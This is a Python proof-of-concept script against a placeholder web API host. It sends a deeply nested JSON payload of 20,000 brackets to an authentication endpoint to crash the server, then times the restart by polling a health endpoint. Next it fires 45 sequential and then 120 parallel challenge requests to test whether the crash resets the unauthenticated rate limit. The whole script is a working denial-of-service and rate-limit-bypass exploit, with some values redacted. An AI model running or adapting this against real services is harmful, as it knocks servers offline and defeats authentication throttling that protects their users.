import socket,ssl,time,json,threading
HOST="<HOST>"; CTX=ssl.create_default_context()
def raw_conn(timeout=15):
    s=socket.create_connection((HOST,443),timeout=timeout); ss=CTX.wrap_socket(s,server_hostname=HOST); ss.settimeout(20); return ss
def http(ss,method,path,body):
    h=method+" "+path+" HTTP/1.1\r\nHost: "+HOST+"\r\nConnection: close\r\nContent-Type: application/json\r\n"
    b=body.encode() if isinstance(body,str) else body
    h+="Content-Length: %d\r\n\r\n"%len(b); ss.sendall(h.encode()+b); buf=b""
    while True:
        try: c=ss.recv(65536)
        except Exception: break
        if not c: break
        buf+=c
    return buf
def health():
    try:
        ss=raw_conn(8); r=http(ss,"GET","/health",""); ss.close()
        code=int(r.split(b"\r\n",1)[0].split()[1]); body=r.split(b"\r\n\r\n",1)[1] if b"\r\n\r\n" in r else b""
        return code,body
    except Exception: return 0,b""
def challenge(addr):
    try:
        ss=raw_conn(10); r=http(ss,"POST","/auth/challenge",'{"signer":"%s"}'%addr); ss.close()
    except Exception: return 0,None
    head=r.split(b"\r\n\r\n",1)[0].decode("latin1"); code=int(head.split("\r\n",1)[0].split()[1]); rem=None
    for ln in head.split("\r\n")[1:]:
        k,_,v=ln.partition(":")
        if k.strip().lower()=="x-ratelimit-remaining-unauth": rem=v.strip()
    return code,rem
A="<B64>"
deep="["*20000+"]"*20000
def crash_and_wait():
    try:
        ss=raw_conn(10); http(ss,"POST","/auth/challenge",deep); ss.close()
    except Exception: pass
    <REDACTED>
    while time.time()-t0<40:
        c,b=health()
        if c==200: return time.time()-t0
        time.sleep(0.3)
    return None
print("== cycle A sequential ==")
dt=crash_and_wait(); print("restart %.2f"%dt)
seq=[]
t0=time.time()
for i in range(45):
    c,rem=challenge(A); seq.append((i,c,rem))
print("elapsed %.2f"% (time.time()-t0))
print("first429 idx", next((i for i,c,r in seq if c==429), None))
print("codes",[(i,c,r) for i,c,r in seq[:12]], "...", [(i,c,r) for i,c,r in seq[-6:]])
print("== cycle B parallel 120 ==")
dt=crash_and_wait(); print("restart %.2f"%dt)
res=[]; lock=threading.Lock()
def one(i):
    c,r=challenge(A)
    with lock: res.append((i,c,r))
t0=time.time()
ths=[threading.Thread(target=one,args=(i,)) for i in range(120)]
for x in ths: x.start()
for x in ths: x.join()
print("elapsed %.2f"% (time.time()-t0))
from collections import Counter
print("codes",Counter(c for _,c,_ in res))
ok=[r for _,c,r in res if c==401]
print("n401",len(ok),"min/max rem",min(ok),max(ok) if ok else None)
# print histogram of rem for 401
print("rem sample",sorted(ok,key=<REDACTED> x:int(x) if x and x.isdigit() else 999)[:6], sorted(ok,key=<REDACTED> x:int(x) if x and x.isdigit() else 999)[-6:])
